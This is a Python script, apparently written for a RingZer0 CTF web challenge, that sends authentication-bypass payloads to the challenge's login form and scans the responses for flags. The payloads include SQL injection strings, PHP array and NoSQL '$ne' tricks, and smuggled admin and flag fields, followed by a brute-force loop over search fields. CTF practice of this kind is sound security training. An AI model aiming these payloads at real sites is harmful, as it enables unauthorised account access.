#!/usr/bin/env python3
import html
import http.cookiejar
import itertools
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def flagish(s):
    return re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(s))


def post(data, jar=None):
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar or http.cookiejar.CookieJar()))
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer2-probe/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with opener.open(req, timeout=12) as r:
        return r.read().decode("utf-8", errors="replace"), opener


def get(path="/", opener=None):
    opener = opener or urllib.request.build_opener()
    req = urllib.request.Request(urllib.parse.urljoin(BASE, path), headers={"User-Agent": "codex-farmer2-probe/1.0"})
    with opener.open(req, timeout=12) as r:
        return r.read().decode("utf-8", errors="replace")


def count_cards(text):
    return text.count('<div class="card">')


def names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def show_case(name, data, follow=True):
    jar = http.cookiejar.CookieJar()
    text, opener = post(data, jar)
    print(f"\n=== {name} cards={count_cards(text)} flags={flagish(text)} cookies={[c.name+'='+c.value for c in jar]}")
    print(clean(text)[:1800])
    if follow:
        for path in ["/", "/?id=1", "/?id=2"]:
            page = get(path, opener)
            print(f"--- follow {path} cards={count_cards(page)} flags={flagish(page)}")
            print(clean(page)[:1000])


def main():
    login_cases = [
        ("blank", {"login": "login", "user##login": "", "user##password": ""}),
        ("administrator_blank", {"login": "login", "user##login": "Administrator", "user##password": ""}),
        ("administrator_admin", {"login": "login", "user##login": "Administrator", "user##password": "admin"}),
        ("sql_or_both", {"login": "login", "user##login": "' OR '1'='1", "user##password": "' OR '1'='1"}),
        ("sql_admin_comment", {"login": "login", "user##login": "Administrator' -- ", "user##password": "x"}),
        ("sql_admin_hash", {"login": "login", "user##login": "Administrator' #", "user##password": "x"}),
        ("array_password", {"login": "login", "user##login": "Administrator", "user##password[]": "x"}),
        ("ne_password", {"login": "login", "user##login": "Administrator", "user##password[$ne]": "x"}),
        ("field_smuggle_flag", {"login": "login", "user##login": "Administrator", "user##password": "x", "user##flag": "1"}),
        ("id1_password_x", {"login": "login", "user##id": "1", "user##login": "Administrator", "user##password": "x"}),
    ]
    for name, data in login_cases:
        try:
            show_case(name, data)
        except Exception as e:
            print(f"\n=== {name} ERROR {type(e).__name__}: {e}")

    fields = [
        "user##id", "user##login", "user##password", "user##organization", "user##name",
        "user##firstname", "user##lastname", "user##role", "user##admin", "user##is_admin", "user##flag",
        "user_attribute##user_id", "user_attribute##key", "user_attribute##value",
        "user_attribute##region", "user_attribute##farmer_type", "user_attribute##flag",
    ]
    values = ["1", "2", "Administrator", "admin", "FLAG", "FLAG-", "%", "_", "'", "North", "Cow", ""]
    for field, value in itertools.product(fields, values):
        try:
            text, _ = post({"search": "search", field: value})
        except Exception as e:
            print(f"FIELDERR {field}={value!r}: {e}")
            continue
        cc = count_cards(text)
        c = clean(text)
        if cc not in (0, 20) or "Administrator" in c or "Invalid" in c or "Warning" in c or flagish(text):
            print(f"\n### field {field}={value!r} cards={cc} names={names(text)[:6]} flags={flagish(text)}")
            print(c[:1200])


if __name__ == "__main__":
    main()
